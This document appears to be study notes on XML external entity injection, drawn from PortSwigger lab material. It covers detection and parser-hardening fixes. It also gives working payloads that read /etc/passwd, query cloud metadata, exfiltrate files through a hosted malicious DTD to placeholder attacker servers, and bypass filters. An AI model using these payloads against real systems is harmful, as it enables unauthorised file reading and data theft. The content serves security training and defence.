# XML external entity (XXE) injection

[Back to index](../README.md) | Source: PortSwigger Web Security Academy, *XXE injection*

Placeholders: `TARGET` is the vulnerable site, `COLLABORATOR` is your Burp Collaborator domain and `EXPLOIT-SERVER` is a server you control.

## Description

XML documents can define **entities**, which are variables declared in the DTD (inside `DOCTYPE`). An **external entity** takes its value from a file or URL. If the server's parser resolves entities sent by the user, the attacker can read files and make the server send requests.

| Concept | Syntax | Use |
| --- | --- | --- |
| Internal entity | `<!ENTITY a "text">` then `&a;` | Text replacement |
| External entity | `<!ENTITY a SYSTEM "file:///...">` then `&a;` | Load a file or URL |
| Parameter entity | `<!ENTITY % a "...">` then `%a;` | Only inside the DTD, avoids some filters |

**Variants**

| Variant | Requirement |
| --- | --- |
| File retrieval | A value from the XML appears in the response |
| SSRF | The server can make requests |
| Blind, out-of-band | The server can reach your domain |
| Blind, through errors | Parser errors are shown |
| Blind, with a local DTD | Errors are shown, but outgoing connections are blocked |
| XInclude | You control only one value inside the server's XML |

## How to detect it

**Where to look**

- Requests with an XML body, including SOAP.
- Uploads of XML-based formats: SVG, DOCX, XLSX. An image processor may accept SVG even if the form asks for PNG.
- Normal parameters that the server inserts into an XML document.
- Form or JSON requests: change the `Content-Type` to `text/xml` and send the same data as XML.

**Test in this order**

1. Define a harmless internal entity and use it in each value. If the text appears, entities are resolved.

```xml
<!DOCTYPE foo [ <!ENTITY t "xxetest"> ]>
<lookup><itemId>&t;</itemId></lookup>
```

2. Change it to an external entity with a known file.
3. If nothing is shown, point it to Collaborator.
4. If `&` entities are blocked, use a parameter entity.
5. If you cannot add a `DOCTYPE`, try XInclude.

External entities are disabled by default in many current parsers: libxml2 from version 2.9 (PHP, for example) only loads them if the code asks for it, with options such as `LIBXML_NOENT`. Java parsers still need explicit configuration.

Test **each value** of the XML separately, because only some appear in the response.

## How to fix or prevent it

Disable the parser features you do not need: **external entities, DTDs and XInclude**. It is configured in the library, not by filtering text.

```java
DocumentBuilderFactory f = DocumentBuilderFactory.newInstance();
f.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
f.setXIncludeAware(false);
f.setExpandEntityReferences(false);
```

```python
from defusedxml.ElementTree import fromstring
tree = fromstring(data)
```

Remember that libraries for SVG, Office documents or SOAP have their own parser.

## Techniques and payloads

### 1. Read files

**When:** an XML value is returned in the response, often in an error such as "Invalid product ID".

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<lookup><itemId>&xxe;</itemId><branchId>1</branchId></lookup>
```

Lab: Exploiting XXE using external entities to retrieve files (Apprentice)

### 2. SSRF through XXE

**When:** you want to reach internal services or cloud metadata.

```xml
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/"> ]>
```

The response shows one level at a time. Add each name to the URL to go deeper. This metadata example works only with AWS IMDSv1: IMDSv2 needs a `PUT` request and a header, which an external entity cannot send.

Lab: Exploiting XXE to perform SSRF attacks (Apprentice)

### 3. Detect blind XXE

**When:** the response does not show any value.

```xml
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://COLLABORATOR"> ]>
<lookup><itemId>&xxe;</itemId></lookup>
```

If regular entities are blocked, use a parameter entity, which does not need to be referenced in the data:

```xml
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://COLLABORATOR"> %xxe; ]>
```

Labs:

- Blind XXE with out-of-band interaction (Practitioner)
- Blind XXE with out-of-band interaction via XML parameter entities (Practitioner)

### 4. Exfiltrate a file with an external DTD

**When:** the interaction works and you want data.

Host this file on `EXPLOIT-SERVER`:

```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://COLLABORATOR/?x=%file;'>">
%eval;
%exfil;
```

Send this to the application:

```xml
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://EXPLOIT-SERVER/evil.dtd"> %xxe; ]>
```

`&#x25;` is an encoded `%`, needed to declare one entity inside another. Line breaks often break the URL, so start with a one-line file such as `/etc/hostname`. In old Java versions, `ftp://` allowed several lines.

Lab: Exploiting blind XXE to exfiltrate data using a malicious external DTD (Practitioner)

### 5. Show a file in an error message

**When:** the application returns the parser's error.

Same as above, with this DTD, which tries to open a path containing the file's content:

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///invalid/%file;'>">
%eval;
%error;
```

This accepts several lines, unlike the previous technique.

Lab: Exploiting blind XXE to retrieve data via error messages (Practitioner)

### 6. Reuse a DTD that is already on the server

**When:** errors are shown, but the server cannot connect outside.

**Identify:** look for an existing DTD. If the file is missing, you get a different error.

```xml
<!DOCTYPE foo [
<!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
%local_dtd;
]>
```

Then redefine one of its entities. In that DTD, `ISOamso` works:

```xml
<!DOCTYPE foo [
<!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
<!ENTITY % ISOamso '
<!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
<!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
&#x25;eval;
&#x25;error;
'>
%local_dtd;
]>
```

**Why it works:** the XML specification forbids using a parameter entity inside another declaration in the internal subset, but allows it in an external DTD. As the first declaration of an entity wins, your version of `ISOamso` replaces the original, and it is expanded in the context of the external DTD.

Lab: Exploiting XXE to retrieve data by repurposing a local DTD (Expert)

### 7. XInclude

**When:** you control only a value that ends up inside the server's XML, so you cannot add a `DOCTYPE`.

```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>
```

`parse="text"` is needed because the file is not valid XML. URL-encode it if it goes in a form parameter.

Lab: Exploiting XInclude to retrieve files (Practitioner)

### 8. XXE in an uploaded file

**When:** the server processes images or documents.

**Identify:** it accepts SVG and shows a converted image. The file content appears drawn in it.

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg" version="1.1">
  <text font-size="16" x="0" y="16">&xxe;</text>
</svg>
```

Lab: Exploiting XXE via image file upload (Practitioner)

### 9. Change the content type

**When:** the endpoint uses forms or JSON, but may accept XML. The theory explains it without a dedicated lab.

```http
POST /action HTTP/1.1
Host: TARGET
Content-Type: text/xml

<?xml version="1.0" encoding="UTF-8"?><foo>bar</foo>
```

## Beyond the Academy

Additions that do not come from the Academy.

### Files with special characters

Characters such as `<` and `&` break the XML. In PHP, encode the content first:

```xml
<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/config.php">
```

With an external DTD you can also wrap the file in `CDATA`.

### Office documents

DOCX and XLSX are ZIP files. Unpack, add the `DOCTYPE` to `word/document.xml`, `xl/workbook.xml` or `[Content_Types].xml`, and pack again:

```bash
unzip doc.docx -d d && vi d/word/document.xml && (cd d && zip -r ../evil.docx .)
```

### More places

- SAML: the `SAMLResponse` is XML in Base64.
- RSS feeds, sitemaps, SOAP and WSDL import, map files (KML, GPX).
- PDF generators and EPUB readers.

### Directory listing in Java

With `file:///`, some Java parsers return the list of files when the path is a folder.

### Filter bypasses

- Change the encoding of the document, for example to UTF-16 or UTF-7. A text filter will not recognise it.
- Use `PUBLIC` instead of `SYSTEM`: `<!ENTITY xxe PUBLIC "x" "file:///etc/passwd">`.

### Do not test entity expansion

"Billion laughs" causes denial of service. Do not send it to a real system. Resolving an internal entity is not a vulnerability by itself, because many parsers limit the expansion. Confirm the library, version and limits with the client instead.

### Avoiding false positives

A DNS interaction may come from a security product that scans URLs. Confirm with HTTP, checking the `User-Agent` (for example `Java/1.8`), or by exfiltrating the server's hostname.

## Review questions

Self-check questions on the causes, limits and defences of this topic. Click one to see its answer.

<details>
<summary>Why does blind exfiltration usually need an external DTD?</summary>

The content of the file has to be placed inside a URL, by using a parameter entity within the definition of another entity. The XML specification does not allow that in the internal subset, but it does in an external DTD.

</details>

<details>
<summary>How can a file be read if the server has no outbound access?</summary>

Through an error message. A DTD that already exists on the server is loaded, and one of its entities is redefined to cause an error that includes the content of the file. It needs a known DTD path and visible parser errors.

</details>

<details>
<summary>Is disabling external general entities enough?</summary>

No. Parameter entities and the loading of external DTDs can still produce requests, and XInclude is a separate feature. Internal entities also remain available for denial of service. Rejecting any `DOCTYPE` covers most of this, and XInclude must stay disabled.

</details>

<details>
<summary>Why is an API that uses only JSON worth testing for XXE?</summary>

Some frameworks choose the parser from the `Content-Type`, so the same endpoint may accept XML that nobody intended to support. XML is also present in SVG, Office documents and SAML messages.

</details>

## References

- [Top 10 web hacking techniques of 2018 (#7, local DTD reuse)](https://portswigger.net/research/top-10-web-hacking-techniques-of-2018)
